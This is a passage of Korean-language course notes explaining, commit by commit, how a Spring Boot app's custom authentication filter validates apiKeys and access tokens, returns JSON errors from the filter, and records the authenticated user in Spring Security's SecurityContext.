- **[61~64]** apiKey도 없고 엑세스 토큰도 없으면 로그인하지 않은 요청입니다. 110강에서 본 것처럼 이 필터는 "신분증 확인"만 하는 곳이므로 거절하지 않고 그대로 통과시킵니다. 로그인이 필요한 API라면 그 판단은 다른 곳(지금은 `Rq.getActor`의 `401-1`)이 합니다.
- **[66]** 인증정보가 있는 경우입니다. 지금은 아무 처리 없이 통과시키며, 111강에서 이 줄 앞에 인증 코드가 들어갑니다.

| 경우 | 요청 | 필터의 동작 |
|---|---|---|
| 인증정보 없음 | `Authorization` 헤더도, `apiKey`·`accessToken` 쿠키도 없음 | [61~64]에서 통과 |
| 인증정보 있음 | apiKey나 엑세스 토큰 중 하나 이상 | [66]에서 통과 (111강에서 인증 추가) |

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 111강: accessToken, apiKey 둘 중 하나라도 있으면 인증 수행

110강에서 인증정보가 하나도 없는 요청은 통과시켰습니다. 이번에는 반대로 apiKey나 엑세스 토큰이 **하나라도 있으면** 필터에서 인증을 수행합니다. 방식은 75강 이후의 `Rq.getActor`와 같습니다. 엑세스 토큰이 유효하면 토큰 안의 정보로 회원 객체를 만들고, 아니면 apiKey로 DB에서 회원을 찾고, 엑세스 토큰이 왔는데 유효하지 않았다면 새 엑세스 토큰을 발급해 쿠키와 헤더에 실어 줍니다.

강의 노트에 따르면 지금은 `Rq.getActor`의 로직과 **중복**됩니다. 인증은 요청당 필터에서 딱 한 번만 하면 되므로, `Rq.getActor` 쪽 로직은 나중에 제거할 예정입니다.

강의 제목대로 이 커밋에서는 `ApiV1PostControllerTest`의 `t11`(잘못된 apiKey로 글 쓰기)이 실패합니다. 필터에서 던진 `ServiceException`은 컨트롤러 밖에서 나온 예외라 11강의 `GlobalExceptionHandler`가 처리하지 못하기 때문입니다. 112강에서 고칩니다.

### 커밋 107: 필터에서 accessToken 또는 apiKey로 인증 수행 (111강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | `MemberService` 주입. 엑세스 토큰이 유효하면 payload로 `Member` 객체를 만들고, 아니면 apiKey로 회원 조회(실패 시 `401-3`). 엑세스 토큰이 왔는데 유효하지 않았으면 새로 발급해 쿠키·헤더에 설정 |
| `src/main/java/com/back/global/rq/Rq.java` | 필터에서 쓸 수 있도록 `setHeader`를 `private`에서 `public`으로 변경 |

필터가 실제로 회원을 확인하기 시작합니다. 확인 방식은 현재 `Rq.getActor`의 로직을 그대로 옮긴 것이고, 이번 커밋에서는 두 곳에 같은 로직이 있습니다. 필터에서 찾은 `member`는 아직 어디에도 넘기지 않습니다.

이 커밋에서는 `ApiV1PostControllerTest.t11`(`Authorization: Bearer wrong-api-key`로 글 쓰기)이 실패합니다(강의 제목 "t11 실패"). `t11`은 `ApiV1PostController.write`가 처리하고 `401-3` JSON이 오기를 기대하는데, 이제 잘못된 apiKey는 필터의 [89]에서 `ServiceException`이 되어 컨트롤러에 닿지 않고, 그 예외를 JSON 응답으로 바꿔 줄 곳도 없기 때문입니다. 112에서 고칩니다.

#### 코드 상세 설명

> 줄 번호는 107 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
86      public void setHeader(String name, String value) {
```

- **[86]** 응답 헤더를 설정하는 메서드입니다. 108강의 `getHeader`, `getCookieValue`와 같은 이유로 `public`이 됩니다. `setCookie`는 이미 `public`이었습니다.

**② `CustomAuthenticationFilter.java`**

```java
  3  import com.back.domain.member.member.entity.Member;
  4  import com.back.domain.member.member.service.MemberService;
...
 21  public class CustomAuthenticationFilter extends OncePerRequestFilter {
 22      private final MemberService memberService;
 23      private final Rq rq;
...
 62          boolean isApiKeyExists = !apiKey.isBlank();
 63          boolean isAccessTokenExists = !accessToken.isBlank();
 64
 65          if (!isApiKeyExists && !isAccessTokenExists) {
 66              filterChain.doFilter(request, response);
 67              return;
 68          }
 69
 70          Member member = null;
 71          boolean isAccessTokenValid = false;
 72
 73          if (isAccessTokenExists) {
 74              Map<String, Object> payload = memberService.payload(accessToken);
 75
 76              if (payload != null) {
 77                  int id = (int) payload.get("id");
 78                  String username = (String) payload.get("username");
 79                  String name = (String) payload.get("name");
 80                  member = new Member(id, username, name);
 81
 82                  isAccessTokenValid = true;
 83              }
 84          }
 85
 86          if (member == null) {
 87              member = memberService
 88                      .findByApiKey(apiKey)
 89                      .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
 90          }
 91
 92          if (isAccessTokenExists && !isAccessTokenValid) {
 93              String actorAccessToken = memberService.genAccessToken(member);
 94
 95              rq.setCookie("accessToken", actorAccessToken);
 96              rq.setHeader("Authorization", actorAccessToken);
 97          }
 98
 99          filterChain.doFilter(request, response);
100     }
```

- **[22]** 토큰 검증·회원 조회·토큰 발급에 쓸 `MemberService`를 주입받습니다. 105에서 순환참조를 끊어 두었으므로 필터가 `MemberService`를 직접 받아도 문제없습니다.
- **[65~68]** 110강의 분기입니다. 여기를 지나 [70]에 왔다면 apiKey나 엑세스 토큰 중 **하나 이상은 있다**는 뜻입니다.
- **[70~71]** 찾은 회원과 "엑세스 토큰이 유효했는가"를 담을 변수입니다. 처음에는 못 찾았고(`null`), 유효하지 않다(`false`)고 두고 시작합니다.
- **[73~84]** **1단계: 엑세스 토큰으로 시도.** 엑세스 토큰이 왔을 때만 72강의 `payload`로 서명을 검증하며 내용을 꺼냅니다.
  - **[76]** 위조됐거나 만료된 토큰이면 `payload`가 `null`이라 이 블록을 건너뜁니다. 예외를 던지지 않으므로 2단계로 넘어갈 수 있습니다.
  - **[77~80]** 토큰 안의 `id`, `username`, `name`으로 `Member` 객체를 **DB 조회 없이** 만듭니다. `Member`의 `(int id, String username, String name)` 생성자를 씁니다. `payload.get(...)`의 반환 타입이 `Object`라서 `(int)`, `(String)`으로 형변환합니다. `Rq.getActor`의 현재 코드와 같은 방식입니다.
  - **[82]** 여기까지 왔다면 토큰이 유효했다고 기록합니다.
- **[86~90]** **2단계: apiKey로 대체.** 1단계에서 회원을 얻지 못했으면(토큰이 없거나 유효하지 않으면) apiKey로 DB에서 찾고, 없으면 `401-3` 예외를 던집니다.
- **[92~97]** **엑세스 토큰 재발급.** 엑세스 토큰을 보냈는데 유효하지 않았다면(예: 만료), [86~90]에서 apiKey로 찾은 회원으로 새 토큰을 만들어 `accessToken` 쿠키와 `Authorization` 응답 헤더에 실어 줍니다. 그러면 다음 요청부터는 새 토큰을 쓸 수 있습니다. `Rq.getActor`에 있는 것과 같은 코드입니다.
- **[99]** 인증을 통과한 요청을 다음으로 넘깁니다. 이번 커밋에서는 찾은 `member`를 다른 곳에 전달하지 않으므로, 컨트롤러에서는 여전히 `Rq.getActor`가 같은 확인을 한 번 더 합니다. 강의 노트대로 인증은 요청당 필터에서 한 번이면 되므로, `Rq.getActor`의 로직은 나중에 제거될 예정입니다.
- `Rq.getActor`와 다른 점이 하나 있습니다. `getActor`는 apiKey가 비어 있으면 `401-1`을 던지지만, 이 필터에는 그 검사가 없습니다. 유효한 엑세스 토큰만 있고 apiKey가 없는 요청은 필터를 통과합니다(이후 `getActor`를 부르는 API라면 거기서 `401-1`).

| 경우 | 요청 | 필터의 동작 |
|---|---|---|
| 인증정보 없음 | 헤더·쿠키 없음 | 그대로 통과 (110강) |
| 유효한 엑세스 토큰 | `Authorization: Bearer {apiKey} {accessToken}` | 토큰으로 `Member` 생성, 통과 |
| 엑세스 토큰 만료·위조, apiKey 정상 | `Authorization: Bearer {apiKey} {잘못된 토큰}` | apiKey로 회원 조회, 새 토큰을 쿠키·헤더에 설정, 통과 |
| apiKey만, 정상 | `Authorization: Bearer {apiKey}` | apiKey로 회원 조회, 통과 |
| apiKey가 틀림 (엑세스 토큰 없음) | `Authorization: Bearer wrong-api-key` | `ServiceException("401-3", ...)` 발생, 컨트롤러에 닿지 않음 |

**테스트 결과**: `./gradlew test` 37개 중 1개 실패

- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong authorization header`

## 112강: 필터에서는 예외 처리를 직접 해야 한다, t11 성공

111강부터 apiKey가 유효하지 않은 요청은 컨트롤러에 들어가기 전에 필터에서 **입구컷**됩니다. 이때 필터가 던진 `ServiceException`은 11강에서 만든 `GlobalExceptionHandler`(`@RestControllerAdvice`)가 잡아 주지 않습니다. `GlobalExceptionHandler`는 컨트롤러(스프링 MVC) 안에서 난 예외를 처리하는데, 필터는 그보다 앞에서 동작하기 때문입니다. 아쉽게도 필터에서는 예외 처리를 직접 해야 합니다.

그래서 필터 본문을 `try`로 감싸고, `ServiceException`이 나면 그 안의 `RsData`로 상태 코드와 JSON 본문을 직접 써서 응답합니다. 이제 `t11`이 기대하는 `401`, `401-3` 응답이 나옵니다. 다만 요청이 컨트롤러까지 가지 않으므로, `t11`에서 "어느 컨트롤러의 어느 메서드가 처리했는지" 검사하는 두 줄은 지웁니다.

### 커밋 108: 필터에서 `ServiceException`을 직접 JSON 응답으로 처리 (112강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | 기존 본문을 `work` 메서드로 옮기고, `doFilterInternal`에서 `work`를 `try`로 감싸 `ServiceException`이 나면 `RsData`의 상태 코드·`resultCode`·`msg`로 JSON 응답을 직접 씀 |
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | `t11`에서 처리한 컨트롤러·메서드를 검사하는 `handler()` 두 줄 삭제 |

107에서 실패하던 `t11`을 통과시키는 커밋입니다. 필터에서 난 인증 오류도 컨트롤러에서 난 오류와 같은 모양(`resultCode`, `msg`)의 JSON으로 응답합니다.

#### 코드 상세 설명

> 줄 번호는 108 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `CustomAuthenticationFilter.java`**

```java
  7  import com.back.global.rsData.RsData;
...
 26      @Override
 27      protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
 28          logger.debug("Processing request for " + request.getRequestURI());
 29
 30          try {
 31              work(request, response, filterChain);
 32          } catch (ServiceException e) {
 33              RsData<Void> rsData = e.getRsData();
 34              response.setContentType("application/json");
 35              response.setStatus(rsData.statusCode());
 36              response.getWriter().write("""
 37                      {
 38                          "resultCode": "%s",
 39                          "msg": "%s"
 40                      }
 41                      """.formatted(rsData.resultCode(), rsData.msg()));
 42          }
 43      }
 44
 45      private void work(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
 46          // API 요청이 아니라면 패스
 47          if (!request.getRequestURI().startsWith("/api/")) {
...
103          if (member == null) {
104              member = memberService
105                      .findByApiKey(apiKey)
106                      .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
107          }
...
116          filterChain.doFilter(request, response);
117      }
```

- **[45~117]** 107까지 `doFilterInternal`에 있던 코드 전체를 `work`라는 `private` 메서드로 옮겼습니다. 내용은 그대로입니다. 이렇게 하면 `doFilterInternal`은 "`work`를 실행하고, 예외가 나면 응답을 만든다"는 일만 하게 되어, 긴 본문 전체를 `try` 블록 안에 들여쓰지 않아도 됩니다.
- **[30~31]** `work`를 `try`로 감쌉니다. `work` 안의 [65](`401-2`), [106](`401-3`)에서 던진 `ServiceException`이 [32]로 옵니다.
- **[32]** 필터는 스프링 MVC(`DispatcherServlet`)보다 앞에서 동작하므로, 11강의 `GlobalExceptionHandler`가 처리해 주지 않습니다. 그래서 필터에서 직접 잡습니다. `ServiceException`만 잡으므로 다른 종류의 예외는 지금처럼 밖으로 나갑니다.
- **[33]** 11강에서 만든 `ServiceException.getRsData()`로 예외에 담긴 `resultCode`, `msg`를 `RsData`로 받습니다. `RsData`는 `resultCode`의 앞부분(`401-3`이면 `401`)을 `statusCode`로 계산해 둡니다.
- **[34]** 응답이 JSON이라고 알립니다. 107강 실험 1(커밋 101)에서는 `application/json;charset=UTF-8`로 문자셋까지 적었지만, 여기서는 `application/json`만 적었습니다(강의 원본 그대로).
- **[35]** `statusCode`로 HTTP 상태 코드를 정합니다. `401-3`이면 `401 Unauthorized`입니다. `GlobalExceptionHandler`가 `RsData`의 `statusCode`로 응답 상태를 정하는 것과 같은 결과입니다.
- **[36~41]** 응답 본문을 직접 씁니다.
  - `"""`로 감싼 부분은 **텍스트 블록**입니다. 여러 줄 문자열을 `\n`이나 `\"` 없이 보이는 그대로 적을 수 있습니다. 101의 `"{\"resultCode\": ...}"`보다 읽기 쉽습니다.
  - `.formatted(...)`는 문자열 안의 `%s` 자리에 인자를 차례로 넣습니다. 첫 `%s`에 `resultCode`, 둘째 `%s`에 `msg`가 들어갑니다.
  - 값을 문자열에 그대로 끼워 넣으므로, `msg`에 큰따옴표 같은 문자가 들어 있으면 JSON 형식이 깨질 수 있습니다. 지금 필터가 던지는 메시지에는 그런 문자가 없습니다.
- `catch` 블록에서는 `filterChain.doFilter`를 부르지 않습니다. 107강 실험 1과 같이 요청은 여기서 끝나고, 방금 쓴 JSON이 응답이 됩니다. 이것이 강의 제목의 "입구컷"입니다.

**② `ApiV1PostControllerTest.java`**

```java
246      @Test
247      @DisplayName("글 쓰기, with wrong authorization header")
248      void t11() throws Exception {
249          ResultActions resultActions = mvc
250                  .perform(
251                          post("/api/v1/posts")
252                                  .header("Authorization", "Bearer wrong-api-key")
...
263          resultActions
264                  .andExpect(status().isUnauthorized())
265                  .andExpect(jsonPath("$.resultCode").value("401-3"))
266                  .andExpect(jsonPath("$.msg").value("API 키가 유효하지 않습니다."));
267      }
```

- **[263~266]** `.andExpect(handler().handlerType(ApiV1PostController.class))`와 `.andExpect(handler().methodName("write"))` 두 줄이 [263]과 [264] 사이에서 빠졌습니다. 이 두 줄은 "요청을 `ApiV1PostController.write`가 처리했는가"를 검사하는데, 이제 잘못된 apiKey는 필터에서 막혀 **컨트롤러에 도달하지 않으므로** 맞지 않는 검사가 되었습니다.
- **[264~266]** 응답 검사는 그대로입니다. 필터의 [33~41]이 같은 `401`, `401-3`, `API 키가 유효하지 않습니다.`를 돌려줍니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| apiKey가 틀림 | `Authorization: Bearer wrong-api-key` | `401`, `{"resultCode": "401-3", "msg": "API 키가 유효하지 않습니다."}` (필터에서 응답, 컨트롤러 미도달) |
| 헤더 형식이 틀림 | `Authorization: xxx` | `401`, `{"resultCode": "401-2", "msg": "Authorization 헤더가 Bearer 형식이 아닙니다."}` (필터에서 응답) |

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 113강: `UsernamePasswordAuthenticationFilter`보다 `CustomAuthenticationFilter`가 먼저 작동해야 하는 이유 (커밋 없음)

코드는 바꾸지 않습니다. 105강에서 `addFilterBefore`로 우리 필터를 `UsernamePasswordAuthenticationFilter` 바로 앞에 끼워 넣었는데, 왜 하필 그 자리인지 정리합니다. 강의 노트는 시큐리티의 기본 작동 방식과 우리가 원하는 작동 방식을 나란히 보여 줍니다.

| 스프링 시큐리티 기본 작동 방식 | 우리가 원하는 작동 방식 |
|---|---|
| 1. 사용자 요청 | 1. 사용자 요청 |
| | 2. **`CustomAuthenticationFilter`** (추가됨): 우리 방식(apiKey, 엑세스 토큰)으로 일단 인증하고, 그 인증정보를 시큐리티가 이해할 수 있는 방식으로 바꿔 어딘가에 저장 |
| 2. `UsernamePasswordAuthenticationFilter`: 인증 | 3. `UsernamePasswordAuthenticationFilter`: 인증. 하지만 이전 단계에서 이미 인증되었다면 패스 |
| 3. `FilterSecurityInterceptor`: 인가 | 4. `FilterSecurityInterceptor`: 인가 |
| 4. 컨트롤러 액션 메서드 | 5. 컨트롤러 액션 메서드 |

- `UsernamePasswordAuthenticationFilter`는 시큐리티가 기본으로 쓰는 인증 필터입니다. 이 필터는 **우리의 인증방식(apiKey, 엑세스 토큰)을 모릅니다.** 그래서 우리 입장에서는 이 필터가 작동하지 않아야 합니다.
- 그렇다고 이 필터를 없애는 것이 아니라, 그 **앞에서** 우리 필터가 먼저 인증을 끝내 둡니다. 이미 인증된 요청이면 `UsernamePasswordAuthenticationFilter`는 그냥 지나갑니다.
- 인증이 끝난 뒤의 인가(`FilterSecurityInterceptor`)는 시큐리티가 맡습니다. 인가가 제대로 되려면 시큐리티가 "이 요청을 보낸 사람이 누구인지" 알아야 하므로, 우리 필터에서 인증 결과를 시큐리티가 알아듣는 형태로 넘겨 주어야 합니다.

111~112강까지 우리 필터는 2번 칸의 앞부분(우리 방식으로 인증)만 합니다. 찾은 `member`를 어디에도 넘기지 않으므로 시큐리티는 여전히 이 요청이 누구의 요청인지 모릅니다. 노트에도 "어딘가에 저장" 부분은 "아직 이 부분은 진행하지 않음"이라고 되어 있고, 이 작업을 114강에서 합니다.

## 114강: 우리 방식으로 인증에 성공했다면 그 사실을 시큐리티에게 알려 주기

111강부터 `CustomAuthenticationFilter`는 apiKey나 엑세스 토큰으로 회원(`Member`)을 찾아냅니다. 하지만 **시큐리티는 `Member`를 모릅니다.** 우리 방식으로 인증(신원확인)에 성공했더라도 시큐리티는 그 사실을 이해하지 못하므로, 우리가 수동으로 시큐리티에게 알려 줘야 합니다. 강의 노트에 따르면 애초에 JWT를 쓰지 않고 시큐리티가 이해하는 방식으로 로그인했다면 이 과정은 필요 없습니다. 113강의 표에서 "시큐리티가 이해할 수 있는 방식으로 어딘가에 저장"하는 부분입니다.

그 "어딘가"가 **SecurityContext**입니다. 강의 노트의 비유로는 학교에 들어올 때 신분증을 보여 주면 경비 아저씨가 "이 학생은 2학년 3반 김철수구나!"라고 적어 두는 노트입니다. 한마디로 "요청이 들어올 때부터 나갈 때까지, 이 요청의 주인이 누구인지 기억해 주는 임시 메모장"입니다.

| 시점 | SecurityContext 상태 |
|---|---|
| 요청이 들어오면 | 누가 요청을 보냈는지 아직 모름 |
| 인증 과정 | 신분증(토큰, apiKey 등)을 확인해서 "이 사람은 김철수"라고 기록 (우리 필터가 할 일) |
| 인가 과정 | 기록된 정보를 보고 "이 사람이 이 기능을 써도 되는지" 판단 |
| 요청 처리가 끝나면 | 깨끗하게 비워짐. 다음 요청은 다시 처음부터 |

이렇게 요청마다 따로 기록하고 비우므로, 여러 명이 동시에 요청을 보내도 각자의 SecurityContext가 따로 관리되어 정보가 섞이지 않고, 매 요청마다 "이 사람이 누구인지"를 정확하게 확인할 수 있습니다.

### 커밋 109: 필터에서 인증 결과를 `SecurityContextHolder`에 저장 (114강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | (원본 레포의 뒤늦은 수정 2곳 포함, 아래 참고) 인증된 `member`로 시큐리티의 `User`(`UserDetails`)를 만들고, 이를 담은 `UsernamePasswordAuthenticationToken`(`Authentication`)을 `SecurityContextHolder`에 저장 |

필터가 찾아낸 회원을 이제 시큐리티에게 알려 줍니다. 이 코드 이후로 시큐리티는 이 요청을 "인증된 사용자의 요청"으로 봅니다. `SecurityConfig`는 여전히 모든 요청을 허용하고 컨트롤러도 여전히 `Rq.getActor`를 쓰므로, API의 응답은 바뀌지 않습니다.

> **참고: 강의 원본 레포가 뒤늦게 고친 부분도 이 커밋에 함께 들어갔습니다.** 강의 원본 레포는 우리 커밋 104~108을 만든 뒤에 지난 태그(108~112)를 수정했습니다. 이미 올린 104~108은 그대로 두었기 때문에, 그 수정분이 이 커밋에 같이 들어옵니다. 두 군데입니다.
>
> - **[39]** 오류 응답의 `setContentType`이 `"application/json"`에서 `"application/json;charset=UTF-8"`로 바뀌었습니다. 커밋 108 설명에서 "charset이 빠져 있다(강의 원본 그대로)"고 적은 부분을 원본이 고친 것입니다. 한글 `msg`가 깨지지 않습니다.
> - **[69]** `Authorization` 헤더 값이 `Bearer` 한 단어뿐이면 뒤에 공백을 하나 붙입니다. 그러면 바로 아래의 `Bearer ` 형식 검사를 통과하고, 잘라낸 apiKey는 빈 문자열이 됩니다.
>
> 원본은 이 밖에도 우리 커밋 004~049 시점의 코드(`@ManyToOne(fetch = LAZY)`, `BaseEntity.equals`)를 고쳤습니다. 이 부분은 원래부터 원본의 053 태그 이후에 들어 있던 내용이라, 우리 레포에는 커밋 050부터 들어 있습니다.

#### 코드 상세 설명

> 줄 번호는 109 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `CustomAuthenticationFilter.java`**

```java
 13  import org.springframework.security.authentication.UsernamePasswordAuthenticationToken;
 14  import org.springframework.security.core.Authentication;
 15  import org.springframework.security.core.context.SecurityContextHolder;
 16  import org.springframework.security.core.userdetails.User;
 17  import org.springframework.security.core.userdetails.UserDetails;
...
110          if (member == null) {
111              member = memberService
112                      .findByApiKey(apiKey)
113                      .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
114          }
115
116          if (isAccessTokenExists && !isAccessTokenValid) {
117              String actorAccessToken = memberService.genAccessToken(member);
118
119              rq.setCookie("accessToken", actorAccessToken);
120              rq.setHeader("Authorization", actorAccessToken);
121          }
122
123          UserDetails user = new User(
124                  member.getUsername(),
125                  "",
126                  List.of()
127          );
128
129          Authentication authentication = new UsernamePasswordAuthenticationToken(
130                  user,
131                  user.getPassword(),
132                  user.getAuthorities()
133          );
134
135          // 이 시점 이후부터는 시큐리티가 이 요청을 인증된 사용자의 요청이다.
136          SecurityContextHolder
137                  .getContext()
138                  .setAuthentication(authentication);
139
140          filterChain.doFilter(request, response);
141      }
```

- **[13~17]** 이번에 쓰는 시큐리티 클래스들입니다. 모두 `spring-boot-starter-security`(96강)에 들어 있습니다.
- **[110~121]** 111강의 코드입니다. 여기까지 왔다면 `member`에는 엑세스 토큰이나 apiKey로 확인된 회원이 들어 있습니다(실패했다면 [113]에서 예외가 나 112강의 `catch`로 갔습니다).
- **[123~127]** **1단계: 시큐리티가 아는 사용자 객체로 바꾸기.** 시큐리티는 `Member`를 모르므로, 시큐리티가 아는 사용자 형식인 `UserDetails`로 바꿉니다.
  - `UserDetails`는 시큐리티가 "사용자 정보"로 다루는 인터페이스이고, `User`는 시큐리티가 기본으로 제공하는 그 구현 클래스입니다. 변수 타입을 인터페이스(`UserDetails`)로 두었습니다.
  - `User`의 생성자 인자는 순서대로 username, 비밀번호, 권한 목록입니다.
  - 비밀번호는 빈 문자열(`""`)입니다. 인증은 이미 우리 방식으로 끝났으므로 시큐리티가 비밀번호를 확인할 일이 없습니다(116강에서 자세히 봅니다).
  - 권한 목록은 아직 빈 리스트(`List.of()`)입니다. 관리자 권한은 118강에서 넣습니다.
- **[129~133]** **2단계: 인증 정보(`Authentication`)로 감싸기.** `Authentication`은 시큐리티가 "이 요청의 인증 결과"로 다루는 인터페이스이고, `UsernamePasswordAuthenticationToken`은 그 구현 클래스입니다. 인자는 순서대로 주체(principal, 누구인가 → `user`), 자격 증명(credentials, 비밀번호 → `""`), 권한 목록입니다. 이름에 "UsernamePassword"가 들어 있지만, 여기서는 username·password로 로그인하는 데 쓰는 것이 아니라 "인증된 사용자 정보를 담는 그릇"으로 씁니다.
- **[136~138]** **3단계: SecurityContext에 기록하기.** `SecurityContextHolder.getContext()`로 지금 요청의 SecurityContext(114강의 "임시 메모장")를 꺼내고, `setAuthentication`으로 [129]의 인증 정보를 적어 넣습니다. [135]의 주석대로 이 시점 이후로 시큐리티는 이 요청을 인증된 사용자의 요청으로 봅니다. `SecurityContextHolder`는 정적 메서드로 어디서든 꺼낼 수 있으므로, 같은 요청 안에서 뒤에 실행되는 시큐리티 필터나 컨트롤러도 같은 정보를 볼 수 있습니다.
- **[140]** 인증 정보를 기록한 뒤 다음 필터로 넘깁니다. 113강의 표대로 다음은 `UsernamePasswordAuthenticationFilter`이고, 이미 인증된 요청이므로 그냥 지나갑니다.
- 인증정보가 없는 요청(110강의 분기)은 이 코드까지 오지 않으므로 SecurityContext에 아무것도 기록되지 않습니다. 시큐리티 입장에서는 "로그인하지 않은 요청"입니다.

| 경우 | 요청 | SecurityContext |
|---|---|---|
| 인증정보 없음 | 헤더·쿠키 없음 | 비어 있음 (110강 분기에서 통과) |
| 엑세스 토큰 또는 apiKey로 인증 성공 | `Authorization: Bearer {apiKey} {accessToken}` 등 | `User(username, "", 권한 없음)`이 담긴 `Authentication` 저장 |
| apiKey가 틀림 | `Authorization: Bearer wrong-api-key` | 저장 전에 `401-3` 응답 (112강) |

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 115강: id와 nickname을 담을 수 있는 `SecurityUser` 추가

114강에서 시큐리티에게 넘긴 사용자 객체는 시큐리티가 기본으로 제공하는 `User` 클래스입니다. 그런데 `User`에는 아이디(`username`), 비밀번호, 권한 목록을 담는 공간만 있고, 우리 회원의 **id와 nickname(이름)을 저장하는 공간이 없습니다.** 그래서 `User`를 상속해 `id`와 `name` 필드를 더한 `SecurityUser` 클래스를 만들고, 필터에서 `User` 대신 `SecurityUser`를 만들어 시큐리티에게 넘깁니다.

강의 노트에는 제목만 있습니다.

### 커밋 110: `User`를 상속해 id·name을 담는 `SecurityUser` 추가 (115강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityUser.java` | 새 파일. 시큐리티의 `User`를 상속하고 `id`, `name` 필드를 추가. 비밀번호는 생성자 안에서 `""`로 고정 |
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | `new User(...)` 대신 `new SecurityUser(id, username, name, 권한)`으로 사용자 객체 생성. `User` import 삭제 |

SecurityContext에 저장되는 사용자 객체에 회원 id와 이름이 함께 들어가게 됩니다. 저장하는 값만 늘었고 그 값을 읽는 곳은 아직 없으므로, API의 응답은 바뀌지 않습니다.

#### 코드 상세 설명

> 줄 번호는 110 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityUser.java`**

```java
 1  package com.back.global.security;
 2
 3  import lombok.Getter;
 4  import org.springframework.security.core.GrantedAuthority;
 5  import org.springframework.security.core.userdetails.User;
 6
 7  import java.util.Collection;
 8
 9  @Getter
10  public class SecurityUser extends User {
11      private final int id;
12      private final String name;
13
14      public SecurityUser(
15              int id,
16              String username,
17              String name,
18              Collection<? extends GrantedAuthority> authorities
19      ) {
20          super(username, "", authorities); // 우리의 시나리오(REST API)에서는 이 객체의 비밀번호 필드를 활용할 일이 없다.
21          this.id = id;
22          this.name = name;
23      }
24  }
```

- **[10]** 114강에서 쓴 시큐리티의 `User`를 상속합니다. `User`는 `UserDetails`를 구현하므로 `SecurityUser`도 `UserDetails`이고, 필터의 `UserDetails user = ...` 자리에 그대로 들어갈 수 있습니다. username, 비밀번호, 권한 목록과 그 getter(`getUsername`, `getPassword`, `getAuthorities`)는 부모 `User`가 이미 가지고 있습니다.
- **[11~12]** `User`에 없는 회원 id와 이름을 담을 필드입니다. 한 번 만들면 바뀌지 않으므로 `final`입니다.
- **[9]** 롬복의 `@Getter`가 이 클래스의 필드에 대해 `getId()`, `getName()`을 만들어 줍니다. 부모의 필드에는 영향이 없습니다.
- **[18]** 권한 목록의 타입입니다. `GrantedAuthority`는 시큐리티가 "권한 하나"를 나타내는 인터페이스이고, `Collection<? extends GrantedAuthority>`는 "`GrantedAuthority`나 그 구현 클래스들의 묶음"이라는 뜻입니다. 부모 `User` 생성자의 세 번째 인자 타입과 같아서 그대로 넘길 수 있습니다.
- **[20]** `super(...)`로 부모 `User`의 생성자를 부릅니다. 생성자 인자에서 비밀번호를 아예 받지 않고 `""`로 고정했습니다. 주석대로 REST API 시나리오에서는 이 객체의 비밀번호 필드를 쓸 일이 없기 때문입니다. 114강에서 필터가 매번 `""`를 넘기던 것을 클래스 안으로 옮긴 셈입니다.

**② `CustomAuthenticationFilter.java`**

```java
 13  import org.springframework.security.authentication.UsernamePasswordAuthenticationToken;
 14  import org.springframework.security.core.Authentication;
 15  import org.springframework.security.core.context.SecurityContextHolder;
 16  import org.springframework.security.core.userdetails.UserDetails;
...
122          UserDetails user = new SecurityUser(
123                  member.getId(),
124                  member.getUsername(),
125                  member.getName(),
126                  List.of()
127          );
128
129          Authentication authentication = new UsernamePasswordAuthenticationToken(
130                  user,
131                  user.getPassword(),
132                  user.getAuthorities()
133          );
```

- **[13~16]** 이제 `User`를 직접 쓰지 않으므로 `org.springframework.security.core.userdetails.User` import가 빠졌습니다. `SecurityUser`는 같은 패키지(`com.back.global.security`)라 import가 필요 없습니다.
- **[122~127]** 114강의 `new User(username, "", List.of())`가 `new SecurityUser(id, username, name, List.of())`로 바뀌었습니다.
  - `member.getName()`은 `Member`의 `nickname`을 돌려주는 메서드입니다(6강). 엑세스 토큰으로 만든 `Member`든 apiKey로 DB에서 찾은 `Member`든 id, username, name이 들어 있으므로 어느 경로든 같은 값이 채워집니다.
  - 변수 타입은 여전히 `UserDetails`입니다. 그래서 [131~132]의 `user.getPassword()`, `user.getAuthorities()`는 그대로 쓸 수 있습니다. 다만 이 타입으로는 `getId()`, `getName()`을 바로 부를 수 없고, 꺼내 쓸 때는 `SecurityUser`로 형변환해야 합니다.
- **[129~133]** 바뀌지 않았습니다. 주체(principal) 자리에 이제 `SecurityUser`가 들어가므로, SecurityContext에 회원 id와 이름까지 기록됩니다.

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 116강: JWT 방식에서는 시큐리티의 인증·인가 기능 중 인가만 쓴다 (커밋 없음)

